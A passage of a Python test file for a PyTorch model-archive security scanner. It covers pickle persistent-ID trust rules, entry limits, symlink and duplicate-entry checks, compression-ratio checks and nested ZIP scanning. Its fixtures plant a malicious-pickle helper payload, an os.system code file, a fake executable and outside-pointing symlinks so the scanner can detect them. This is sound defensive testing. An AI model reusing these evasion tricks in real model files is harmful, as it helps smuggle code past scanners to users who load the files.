    assert not any(check.rule_code == "S212" and check.status == CheckStatus.FAILED for check in persistent_id_checks)
    assert any(
        check.status == CheckStatus.PASSED
        and check.severity == IssueSeverity.INFO
        and check.details.get("opcode") == "PERSID"
        and check.details.get("pytorch_storage_key") == "0"
        and check.details.get("trusted_pytorch_archive_context") is True
        for check in persistent_id_checks
    )


def test_pytorch_zip_scanner_trusts_redacted_untyped_storage_binpersid_preview() -> None:
    details: dict[str, Any] = {
        "pickle_rule_code": "PERSISTENT_ID",
        "opcode": "BINPERSID",
        "persistent_id_preview": (
            "tuple(str_span(len=7), global:torch.storage.UntypedStorage, str_span(len=1), str_span(len=3), int:1)"
        ),
    }

    assert PyTorchZipScanner._is_pytorch_storage_persistent_id_record(details, {"0"}) is True
    assert details["pytorch_storage_persistent_id"] is True
    assert details["pytorch_storage_key"] == "0"


@pytest.mark.parametrize(
    ("preview", "trusted_storage_keys"),
    [
        (
            ("tuple(str_span(len=7), global:torch.storage.UntypedStorage, str_span(len=1), str_span(len=3), int:1)"),
            {"0", "1"},
        ),
        (
            ("tuple(str_span(len=7), global:torch.storage.FakeStorage, str_span(len=1), str_span(len=3), int:1)"),
            {"0"},
        ),
        (
            ("tuple(str_span(len=7), global:torch.storage.UntypedStorage, str_span(len=1), str_span(len=3), int:1)"),
            {"x"},
        ),
        (
            ("tuple(str_span(len=6), global:torch.storage.UntypedStorage, str_span(len=1), str_span(len=3), int:1)"),
            {"0"},
        ),
    ],
)
def test_pytorch_zip_scanner_rejects_untrusted_redacted_binpersid_previews(
    preview: str,
    trusted_storage_keys: set[str],
) -> None:
    details: dict[str, Any] = {
        "pickle_rule_code": "PERSISTENT_ID",
        "opcode": "BINPERSID",
        "persistent_id_preview": preview,
    }

    assert PyTorchZipScanner._is_pytorch_storage_persistent_id_record(details, trusted_storage_keys) is False
    assert "pytorch_storage_persistent_id" not in details
    assert "pytorch_storage_key" not in details


def test_pytorch_zip_scanner_does_not_downgrade_arbitrary_protocol0_persid(
    tmp_path: Path,
) -> None:
    payload = b"Parbitrary-storage-key\n0" + _pytorch_storage_protocol0_persistent_id_payload("0")
    model_path = create_mock_pytorch_zip(
        tmp_path / "arbitrary_protocol0_persistent_id.pt",
        with_pickle=False,
        prefix="archive",
    )
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)
        zipf.writestr("archive/data/0", b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata.get("pickle_verdict") == "suspicious"
    assert any(
        issue.rule_code == "S212"
        and issue.details.get("opcode") == "PERSID"
        and issue.details.get("persistent_id_preview") == 'str:"arbitrary-storage-key"'
        for issue in result.issues
    )
    assert any(
        check.rule_code == "S212"
        and check.status == CheckStatus.FAILED
        and check.details.get("persistent_id_preview") == 'str:"arbitrary-storage-key"'
        for check in result.checks
    )
    serialized_result = result.to_dict(include_private_metadata=True)
    assert any(entry.get("rule_code") == "S212" for entry in _private_actionable_failed_checks(serialized_result))
    assert should_cache_scan_result(serialized_result) is False


def test_pytorch_zip_scanner_does_not_downgrade_protocol0_storage_persid_when_arbitrary_persid_follows(
    tmp_path: Path,
) -> None:
    payload = _pytorch_storage_then_arbitrary_protocol0_persistent_id_payload("0")
    model_path = create_mock_pytorch_zip(
        tmp_path / "storage_then_arbitrary_protocol0_persistent_id.pt",
        with_pickle=False,
        prefix="archive",
    )
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)
        zipf.writestr("archive/data/0", b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        issue.rule_code == "S212"
        and issue.details.get("opcode") == "PERSID"
        and issue.details.get("persistent_id_preview")
        == "str:\"('storage', <class 'torch.FloatStorage'>, '0', 'cpu', 1)\""
        for issue in result.issues
    )
    assert any(
        check.rule_code == "S212" and check.status == CheckStatus.FAILED and check.details.get("opcode") == "PERSID"
        for check in result.checks
    )


def test_pytorch_zip_scanner_does_not_trust_noncanonical_protocol0_storage_persid(
    tmp_path: Path,
) -> None:
    payload = _pytorch_storage_protocol0_persistent_id_payload("0", storage_qualname="torch.FakeStorage")
    model_path = create_mock_pytorch_zip(
        tmp_path / "fake_protocol0_storage_persistent_id.pt",
        with_pickle=False,
        prefix="archive",
    )
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)
        zipf.writestr("archive/data/0", b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata.get("pickle_verdict") == "suspicious"
    assert any(issue.rule_code == "S212" and issue.details.get("opcode") == "PERSID" for issue in result.issues)
    assert any(check.rule_code == "S212" and check.status == CheckStatus.FAILED for check in result.checks)
    serialized_result = result.to_dict(include_private_metadata=True)
    assert any(entry.get("rule_code") == "S212" for entry in _private_actionable_failed_checks(serialized_result))
    assert should_cache_scan_result(serialized_result) is False
    assert not any(
        check.details.get("opcode") == "PERSID" and check.details.get("trusted_pytorch_archive_context") is True
        for check in result.checks
    )


def test_pytorch_zip_scanner_trusts_storage_persistent_ids_with_utf8_byte_key(tmp_path: Path) -> None:
    payload = _pytorch_storage_persistent_id_payload(b"0", size_opcode=b"K\x02")
    model_path = create_mock_pytorch_zip(tmp_path / "storage_persistent_id_bytes.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", payload)
        zipf.writestr("data/0", b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert not any(issue.details.get("pickle_rule_code") == "PERSISTENT_ID" for issue in result.issues)
    assert any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)


def test_pytorch_zip_scanner_does_not_trust_storage_persistent_ids_with_non_utf8_byte_key(
    tmp_path: Path,
) -> None:
    payload = _pytorch_storage_persistent_id_payload(b"\xff")
    model_path = create_mock_pytorch_zip(tmp_path / "storage_persistent_id_non_utf8_bytes.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", payload)
        zipf.writestr("data/0", b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(issue.details.get("pickle_rule_code") == "PERSISTENT_ID" for issue in result.issues)
    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)


def test_pytorch_zip_scanner_does_not_trust_storage_persistent_ids_without_storage_layout(
    tmp_path: Path,
) -> None:
    payload = _pytorch_storage_persistent_id_payload("0")
    model_path = create_mock_pytorch_zip(tmp_path / "storage_persistent_id_untrusted.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(issue.details.get("pickle_rule_code") == "PERSISTENT_ID" for issue in result.issues)
    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)


def test_pytorch_zip_scanner_does_not_trust_storage_persistent_ids_with_only_data_directory(
    tmp_path: Path,
) -> None:
    payload = _pytorch_storage_persistent_id_payload("0")
    model_path = create_mock_pytorch_zip(tmp_path / "storage_persistent_id_directory.pt", with_pickle=False)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", payload)
        zipf.writestr("data/", b"")

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(issue.details.get("pickle_rule_code") == "PERSISTENT_ID" for issue in result.issues)
    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)


def test_pytorch_zip_scanner_does_not_trust_storage_persistent_ids_with_non_ascii_digit_blob(
    tmp_path: Path,
) -> None:
    _assert_non_ascii_storage_key(tmp_path, ("0"), ("storage_persistent_id_non_ascii_digit.pt"), ("data/\uff10"))


def test_pytorch_zip_scanner_does_not_trust_storage_persistent_ids_with_unrelated_blob(
    tmp_path: Path,
) -> None:
    _assert_non_ascii_storage_key(tmp_path, ("1"), ("storage_persistent_id_unrelated_blob.pt"), ("data/0"))


def test_pytorch_zip_scanner_scopes_storage_persistent_id_trust_by_prefix(tmp_path: Path) -> None:
    payload = _pytorch_storage_persistent_id_payload("0", size_opcode=b"K\x02")
    model_path = tmp_path / "mixed_storage_persistent_id.pt"
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("good/version", "3")
        zipf.writestr("good/data.pkl", payload)
        zipf.writestr("good/data/0", b"\x00" * 8)
        zipf.writestr("evil/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    persistent_id_issues = [
        issue for issue in result.issues if issue.details.get("pickle_rule_code") == "PERSISTENT_ID"
    ]
    assert any(issue.details.get("pickle_filename") == "evil/data.pkl" for issue in persistent_id_issues)
    assert not any(issue.details.get("pickle_filename") == "good/data.pkl" for issue in persistent_id_issues)

    trusted_checks = [check for check in result.checks if check.details.get("trusted_pytorch_archive_context") is True]
    assert any(check.details.get("pickle_filename") == "good/data.pkl" for check in trusted_checks)


def test_pytorch_zip_scanner_entry_limit(tmp_path: Path) -> None:
    """Test that scanner enforces archive entry count limits."""
    zip_path = tmp_path / "model.pt"

    # Create archive with many entries (exceeding default limit)
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        # Create entries exceeding the limit
        for i in range(15):
            zipf.writestr(f"entry_{i}.txt", "data")

    # Use a low limit for testing
    scanner = PyTorchZipScanner(config={"max_archive_entries": 10})
    result = scanner.scan(str(zip_path))

    # Should have warning about entry count
    entry_issues = [
        i
        for i in result.issues
        if "entries" in i.message.lower() and ("max" in i.message.lower() or "limit" in i.message.lower())
    ]
    assert len(entry_issues) > 0
    assert entry_issues[0].severity == IssueSeverity.WARNING
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_entry_limit" in result.metadata["scan_outcome_reasons"]
    assert entry_issues[0].details["analysis_incomplete"] is True
    entry_check = next(check for check in result.checks if check.name == "Archive Entry Limit")
    assert entry_check.message == (
        "Archive contains 16 entries (max processed: 10); 6 entries were skipped and scan coverage is incomplete"
    )


def test_pytorch_zip_scanner_entry_limit_skips_late_entries(tmp_path: Path) -> None:
    """Entries after the configured archive-entry cap should not be processed as covered."""
    zip_path = tmp_path / "late_symlink_after_entry_limit.pt"
    symlink_target = tmp_path / "late-target"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("entry_0.txt", "data")
        zipf.writestr("entry_1.txt", "data")
        symlink_info = zipfile.ZipInfo("late_symlink")
        symlink_info.create_system = 3
        symlink_info.external_attr = (stat.S_IFLNK | 0o777) << 16
        symlink_info.compress_type = zipfile.ZIP_STORED
        zipf.writestr(symlink_info, str(symlink_target))

    scanner = PyTorchZipScanner(config={"max_archive_entries": 3})
    result = scanner.scan(str(zip_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_entry_limit" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "Archive Entry Limit"
        and check.status == CheckStatus.FAILED
        and check.details["processed_entries"] == 3
        and check.details["dropped_entry_count"] == 1
        for check in result.checks
    )
    assert not any(
        check.name == "Symlink Safety Validation" and "late_symlink" in check.message for check in result.checks
    )


def test_pytorch_zip_entry_validation_checks_timeout_between_members(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    zip_path = tmp_path / "entry-validation-timeout.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        for index in range(3):
            symlink_info = zipfile.ZipInfo(f"link_{index}")
            symlink_info.create_system = 3
            symlink_info.external_attr = (stat.S_IFLNK | 0o777) << 16
            symlink_info.compress_type = zipfile.ZIP_STORED
            zipf.writestr(symlink_info, str(tmp_path / f"target_{index}"))

    scanner = PyTorchZipScanner(config={"max_archive_entries": 3})
    checked_members: list[str] = []
    timeout_checks = 0
    original_read_symlink_target = scanner._read_symlink_target

    def track_symlink_read(
        zip_file: zipfile.ZipFile,
        info: zipfile.ZipInfo,
        result: ScanResult,
    ) -> tuple[str, bool]:
        checked_members.append(info.filename)
        return original_read_symlink_target(zip_file, info, result)

    def check_timeout() -> None:
        nonlocal timeout_checks
        timeout_checks += 1
        if timeout_checks == 2:
            raise TimeoutError("entry validation deadline exceeded")

    monkeypatch.setattr(scanner, "_read_symlink_target", track_symlink_read)
    monkeypatch.setattr(scanner, "_check_timeout", check_timeout)

    result = scanner.scan(str(zip_path))

    assert checked_members == ["link_0"]
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_scan_timeout" in result.metadata["scan_outcome_reasons"]


def test_pytorch_zip_scanner_entry_limit_passes(tmp_path: Path) -> None:
    """Test that scanner passes when entry count is within limits."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        data = pickle.dumps({"weights": [1, 2, 3]})
        zipf.writestr("data.pkl", data)

    scanner = PyTorchZipScanner(config={"max_archive_entries": 2})
    result = scanner.scan(str(zip_path))

    entry_checks = [check for check in result.checks if check.name == "Archive Entry Limit"]
    assert len(entry_checks) == 1
    assert entry_checks[0].status == CheckStatus.PASSED
    assert entry_checks[0].details == {"entry_count": 2, "max_entries": 2}


def test_pytorch_zip_extract_metadata_caps_listed_entries(tmp_path: Path) -> None:
    zip_path = tmp_path / "metadata-entry-limit.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("entry_0.txt", "data")
        zipf.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}))

    metadata = PyTorchZipScanner(config={"max_archive_entries": 2}).extract_metadata(str(zip_path))

    assert metadata["total_files"] == 3
    assert metadata["files"] == ["version", "entry_0.txt"]
    assert metadata["listed_files"] == 2
    assert metadata["max_archive_entries"] == 2
    assert metadata["files_truncated"] is True
    assert metadata["omitted_files"] == 1
    assert metadata["metadata_analysis_incomplete"] is True
    assert metadata["has_data_pkl"] is None
    assert metadata["has_version"] is True

    complete_metadata = PyTorchZipScanner(config={"max_archive_entries": 3}).extract_metadata(str(zip_path))

    assert complete_metadata["files"] == ["version", "entry_0.txt", "data.pkl"]
    assert complete_metadata["listed_files"] == 3
    assert complete_metadata["files_truncated"] is False
    assert complete_metadata["omitted_files"] == 0
    assert complete_metadata["metadata_analysis_incomplete"] is False
    assert complete_metadata["has_data_pkl"] is True
    assert complete_metadata["has_version"] is True


def test_pytorch_zip_extract_metadata_does_not_read_late_duplicate_version(tmp_path: Path) -> None:
    zip_path = tmp_path / "metadata-late-duplicate-version.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("entry_0.txt", "data")
        with pytest.warns(UserWarning, match="Duplicate name"):
            zipf.writestr("version", "omitted-late-version")

    metadata = PyTorchZipScanner(config={"max_archive_entries": 2}).extract_metadata(str(zip_path))

    assert metadata["files"] == ["version", "entry_0.txt"]
    assert metadata["files_truncated"] is True
    assert metadata["pytorch_version"] == "3"


def test_pytorch_zip_extract_metadata_recognizes_prefixed_layout(tmp_path: Path) -> None:
    zip_path = tmp_path / "prefixed-metadata.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("docs/version", "999")
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("archive/data/0", b"weights")

    metadata = PyTorchZipScanner(config={"max_archive_entries": 4}).extract_metadata(str(zip_path))

    assert metadata["has_data_pkl"] is True
    assert metadata["has_version"] is True
    assert metadata["pickle_files"] == ["archive/data.pkl"]
    assert metadata["storage_files"] == 1
    assert metadata["pytorch_version"] == "3"


def test_pytorch_zip_entry_limit_reads_selected_symlink_duplicate(tmp_path: Path) -> None:
    zip_path = tmp_path / "symlink-duplicate-after-limit.pt"
    symlink_target = tmp_path / "selected-target"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        symlink_info = zipfile.ZipInfo("duplicate-entry")
        symlink_info.create_system = 3
        symlink_info.external_attr = 0o120777 << 16
        symlink_info.compress_type = zipfile.ZIP_STORED
        zipf.writestr(symlink_info, str(symlink_target))
        with pytest.warns(UserWarning, match="Duplicate name"):
            zipf.writestr("duplicate-entry", "omitted-late-entry")

    result = PyTorchZipScanner(config={"max_archive_entries": 1}).scan(str(zip_path))

    symlink_checks = [check for check in result.checks if check.name == "Symlink Safety Validation"]
    assert len(symlink_checks) == 1
    assert symlink_checks[0].status == CheckStatus.FAILED
    assert symlink_checks[0].details["target"] == str(symlink_target)


def test_pytorch_zip_entry_limit_qualifies_duplicate_coverage(tmp_path: Path) -> None:
    zip_path = tmp_path / "duplicate-coverage-after-limit.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("duplicate-entry", "first")
        with pytest.warns(UserWarning, match="Duplicate name"):
            zipf.writestr("duplicate-entry", "second")
        zipf.writestr("late-entry", "omitted")

    result = PyTorchZipScanner(config={"max_archive_entries": 2}).scan(str(zip_path))

    duplicate_check = next(check for check in result.checks if check.name == "Duplicate ZIP Entry Collision")
    assert duplicate_check.status == CheckStatus.FAILED
    assert duplicate_check.message == (
        "Duplicate archive entry duplicate-entry has conflicting metadata; "
        "all processed copies will be scanned explicitly; later archive entries remain uninspected"
    )


def test_pytorch_zip_entry_limit_suppresses_archive_wide_clean_claims(tmp_path: Path) -> None:
    zip_path = tmp_path / "late-security-content.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("safe.txt", "benign")
        zipf.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("late.py", "import os\nos.system('echo unsafe')")
        zipf.writestr("late.exe", b"MZ" + (b"\x00" * 1024))

    result = PyTorchZipScanner(config={"max_archive_entries": 2}).scan(str(zip_path))

    structure_checks = [check for check in result.checks if check.name == "PyTorch Structure Validation"]
    assert len(structure_checks) == 1
    assert structure_checks[0].status == CheckStatus.FAILED
    assert structure_checks[0].details["analysis_incomplete"] is True
    assert "missing_file" not in structure_checks[0].details

    archive_wide_clean_checks = {
        "JIT/Script Code Execution Detection",
        "Network Communication Detection",
        "Python Code File Detection",
        "Executable File Detection",
    }
    assert not [
        check
        for check in result.checks
        if check.name in archive_wide_clean_checks and check.status == CheckStatus.PASSED
    ]


@pytest.mark.parametrize("invalid_limit", [0, -1, False, "10"])
def test_pytorch_zip_scanner_entry_limit_rejects_invalid_overrides(invalid_limit: object) -> None:
    """Invalid entry limits should fall back to the bounded default."""
    scanner = PyTorchZipScanner(config={"max_archive_entries": invalid_limit})

    assert scanner.max_archive_entries == scanner.MAX_ARCHIVE_ENTRIES


def test_pytorch_zip_scanner_compression_ratio_check(tmp_path):
    """Test that scanner detects suspicious compression ratios."""

    zip_path = tmp_path / "model.pt"

    # Create a file with extremely high compression ratio (repetitive data compresses well)
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zipf:
        zipf.writestr("version", "3")
        # Create highly compressible data (1MB of zeros will compress to almost nothing)
        highly_compressible = b"\x00" * (1024 * 1024)
        zipf.writestr("suspicious_data.bin", highly_compressible)

    # Use a low threshold for testing
    scanner = PyTorchZipScanner(config={"max_compression_ratio": 50})
    result = scanner.scan(str(zip_path))

    # Should have warning about compression ratio
    ratio_issues = [i for i in result.issues if "compression" in i.message.lower() and "ratio" in i.message.lower()]
    assert len(ratio_issues) > 0
    assert ratio_issues[0].severity == IssueSeverity.WARNING


def test_pytorch_zip_scanner_high_ratio_pickle_marks_scan_inconclusive(tmp_path: Path) -> None:
    """Skipped high-ratio pickle members must fail closed instead of disappearing from coverage."""
    zip_path = tmp_path / "ratio_elided_pickle.pt"
    payload = pickle.dumps(
        {
            "padding": b"\x00" * (1024 * 1024),
            "payload": _malicious_eval_pickle_payload(),
        },
        protocol=4,
    )

    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", payload)

    result = PyTorchZipScanner(config={"max_compression_ratio": 10}).scan(str(zip_path))

    assert result.success is False
    assert result.metadata["analysis_incomplete"] is True
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_compression_ratio_unscanned" in result.metadata["scan_outcome_reasons"]
    ratio_checks = [
        check
        for check in result.checks
        if check.name == "Compression Ratio Check" and check.status == CheckStatus.FAILED
    ]
    assert len(ratio_checks) == 1
    assert ratio_checks[0].details["analysis_incomplete"] is True


def test_pytorch_zip_scanner_recurses_into_nested_zip_members(tmp_path: Path) -> None:
    """Nested ZIP payloads should be recursively routed instead of staying invisible."""
    nested_zip = tmp_path / "nested.zip"
    with zipfile.ZipFile(nested_zip, "w") as archive:
        archive.writestr("payload.pkl", _malicious_eval_pickle_payload())

    zip_path = tmp_path / "nested_payload.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zipf.write(nested_zip, "archive/nested.zip")

    result = PyTorchZipScanner().scan(str(zip_path))

    assert result.metadata["file_size"] == zip_path.stat().st_size
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.location is not None
        and f"{zip_path}:archive/nested.zip:payload.pkl" in issue.location
        for issue in result.issues
    )


def test_pytorch_zip_scanner_recurses_into_zip_members_named_like_pickles(tmp_path: Path) -> None:
    nested_zip = tmp_path / "nested.zip"
    with zipfile.ZipFile(nested_zip, "w") as archive:
        archive.writestr("payload.pkl", _malicious_eval_pickle_payload())

    zip_path = tmp_path / "nested_payload.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zipf.write(nested_zip, "archive/nested.pkl")

    result = PyTorchZipScanner().scan(str(zip_path))

    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.location is not None
        and f"{zip_path}:archive/nested.pkl:payload.pkl" in issue.location
        for issue in result.issues
    )


def test_pytorch_zip_scanner_bounds_nested_zip_member_copy(tmp_path: Path) -> None:
    """Oversized nested ZIP members should fail closed before rescanning."""
    nested_zip, zip_path = _nested_zip_fixture(tmp_path)

    nested_scan_calls: list[str] = []

    result = PyTorchZipScanner(
        config={
            "max_nested_zip_member_bytes": nested_zip.stat().st_size - 1,
            NESTED_SCAN_CALLBACK_CONFIG_KEY: partial(_record_nested_zip_scan, nested_scan_calls),
        }
    ).scan(str(zip_path))

    assert result.success is False
    assert nested_scan_calls == []
    size_checks = [check for check in result.checks if check.name == "Nested ZIP Size Limit"]
    assert len(size_checks) == 1
    assert size_checks[0].details["zip_entries"] == ["archive/nested.zip"]
    assert size_checks[0].details["max_member_bytes"] == nested_zip.stat().st_size - 1
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_nested_archive_size_limit" in result.metadata["scan_outcome_reasons"]


def test_pytorch_zip_scanner_enforces_nested_zip_depth_limit(tmp_path: Path) -> None:
    """Nested ZIP recursion should stop once the shared archive depth cap is reached."""
    _nested_zip, zip_path = _nested_zip_fixture(tmp_path)

    nested_scan_calls: list[str] = []

    result = PyTorchZipScanner(
        config={
            "max_zip_depth": 1,
            "_archive_depth": 1,
            NESTED_SCAN_CALLBACK_CONFIG_KEY: partial(_record_nested_zip_scan, nested_scan_calls),
        }
    ).scan(str(zip_path))

    assert result.success is False
    assert nested_scan_calls == []
    depth_checks = [check for check in result.checks if check.name == "Nested ZIP Depth Limit"]
    assert len(depth_checks) == 1
    assert depth_checks[0].details["zip_entries"] == ["archive/nested.zip"]
    assert depth_checks[0].details["max_depth"] == 1
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_nested_archive_depth_limit" in result.metadata["scan_outcome_reasons"]


def test_pytorch_zip_nested_inconclusive_reason_propagates_to_parent() -> None:
    parent_result = ScanResult(scanner_name="pytorch_zip")
    nested_result = ScanResult(scanner_name="pytorch_zip")
    mark_inconclusive_scan_result(nested_result, PyTorchZipScanner.ENTRY_LIMIT_INCONCLUSIVE_REASON)
    nested_result.finish(success=False)

    PyTorchZipScanner._merge_nested_zip_result(parent_result, nested_result, "archive/nested.zip")

    assert parent_result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert PyTorchZipScanner.ENTRY_LIMIT_INCONCLUSIVE_REASON in parent_result.metadata["scan_outcome_reasons"]
    assert parent_result.metadata["nested_zip_scans"][0]["metadata"]["scan_outcome_reasons"] == [
        PyTorchZipScanner.ENTRY_LIMIT_INCONCLUSIVE_REASON
    ]

    scanner = PyTorchZipScanner()
    scanner.current_file_path = "parent.pt"
    scanner._validate_pytorch_structure([], parent_result)

    structure_check = next(check for check in parent_result.checks if check.name == "PyTorch Structure Validation")
    assert structure_check.message == (
        "PyTorch model is missing 'data.pkl', which is unusual for standard PyTorch models."
    )
    assert structure_check.details == {"missing_file": "data.pkl"}


def test_pytorch_zip_nested_raw_detector_failure_survives_parent_metadata_restore() -> None:
    """Nested raw-detector failures must suppress later parent clean checks."""
    parent_result = ScanResult(scanner_name="pytorch_zip")
    parent_result.add_check(
        name="JIT/Script Code Execution Detection",
        passed=True,
        message="No JIT/Script code execution risks detected",
        location="parent.pt",
    )
    nested_result = ScanResult(scanner_name="zip")
    nested_result.metadata["raw_detector_analysis_failures"] = [
        {
            "detector": "jit_script",
            "context": "parent.pt:archive/nested.zip",
            "coverage_gap": "analysis_failed",
        }
    ]
    nested_result.metadata["raw_detector_failed_detectors"] = ["jit_script"]
    mark_inconclusive_scan_result(nested_result, "raw_detector_analysis_incomplete")
    nested_result.finish(success=False)

    PyTorchZipScanner._merge_nested_zip_result(parent_result, nested_result, "archive/nested.zip")
    scanner = PyTorchZipScanner()
    scanner.add_jit_script_findings([], parent_result, model_type="pytorch", context="parent.pt")

    assert parent_result.metadata["raw_detector_failed_detectors"] == ["jit_script"]
    assert parent_result.metadata["raw_detector_analysis_failures"][0]["detector"] == "jit_script"
    assert not any(
        check.name == "JIT/Script Code Execution Detection" and check.status == CheckStatus.PASSED
        for check in parent_result.checks
    )


def test_pytorch_zip_nested_member_hash_summary_survives_parent_metadata_restore() -> None:
    parent_result = ScanResult(scanner_name="pytorch_zip")
    parent_result.metadata["file_hashes"] = {"sha256": "a" * 64}
    nested_result = ScanResult(scanner_name="zip")
    member_identity = json.dumps({"occurrence": 1, "path": ["inner.pkl"]}, sort_keys=True, separators=(",", ":"))
    nested_result.metadata[MEMBER_FILE_HASHES_METADATA_KEY] = {
        member_identity: {
            "file_hashes": {"sha256": "b" * 64},
            "file_size": 5,
            "hash_complete": True,
            "hash_status": "complete",
            "path_segments": ["inner.pkl"],
            "occurrence": 1,
        }
    }
    nested_result.metadata[MEMBER_FILE_HASHES_TOTAL_METADATA_KEY] = 2
    nested_result.metadata[MEMBER_FILE_HASHES_TRUNCATED_METADATA_KEY] = True
    nested_result.metadata[MEMBER_FILE_HASHES_OMITTED_METADATA_KEY] = 1
    nested_result.finish(success=True)

    PyTorchZipScanner._merge_nested_zip_result(parent_result, nested_result, "archive/nested.zip")

    assert parent_result.metadata["file_hashes"]["sha256"] == "a" * 64
    assert parent_result.metadata[MEMBER_FILE_HASHES_TOTAL_METADATA_KEY] == 2
    assert parent_result.metadata[MEMBER_FILE_HASHES_TRUNCATED_METADATA_KEY] is True
    assert parent_result.metadata[MEMBER_FILE_HASHES_OMITTED_METADATA_KEY] == 1
    member_hashes = parent_result.metadata[MEMBER_FILE_HASHES_METADATA_KEY]
    assert isinstance(member_hashes, dict)
    records = [
        record
        for record in member_hashes.values()
        if isinstance(record, dict) and record.get("path_segments") == ["archive/nested.zip", "inner.pkl"]
    ]
    assert len(records) == 1
    assert records[0]["file_hashes"]["sha256"] == "b" * 64
    nested_scan_metadata = parent_result.metadata["nested_zip_scans"][0]["metadata"]
    assert MEMBER_FILE_HASHES_METADATA_KEY not in nested_scan_metadata
    assert MEMBER_FILE_HASHES_TOTAL_METADATA_KEY not in nested_scan_metadata
    assert MEMBER_FILE_HASHES_TRUNCATED_METADATA_KEY not in nested_scan_metadata
    assert MEMBER_FILE_HASHES_OMITTED_METADATA_KEY not in nested_scan_metadata


def test_pytorch_zip_nested_merge_does_not_deepcopy_accumulated_member_hashes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    parent_result = ScanResult(scanner_name="pytorch_zip")
    parent_result.metadata["file_hashes"] = {"sha256": "a" * 64}
    existing_child = ScanResult(scanner_name="pickle")
    existing_child.metadata["file_hashes"] = {"sha256": "b" * 64}
    parent_result.merge_member_result(existing_child, "existing.pkl")
    accumulated_hashes = parent_result.metadata[MEMBER_FILE_HASHES_METADATA_KEY]
    nested_result = ScanResult(scanner_name="zip")
    nested_result.finish(success=True)
    copied_values: list[object] = []
    original_deepcopy = pytorch_zip_scanner_module.deepcopy

    def track_deepcopy(value: object) -> object:
        copied_values.append(value)
        return original_deepcopy(value)

    monkeypatch.setattr(pytorch_zip_scanner_module, "deepcopy", track_deepcopy)

    PyTorchZipScanner._merge_nested_zip_result(parent_result, nested_result, "archive/nested.zip")

    assert all(value is not accumulated_hashes for value in copied_values)
    assert parent_result.metadata["file_hashes"] == {"sha256": "a" * 64}


def test_pytorch_zip_scanner_checks_timeout_between_nested_archives(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    nested_zip = tmp_path / "nested.zip"
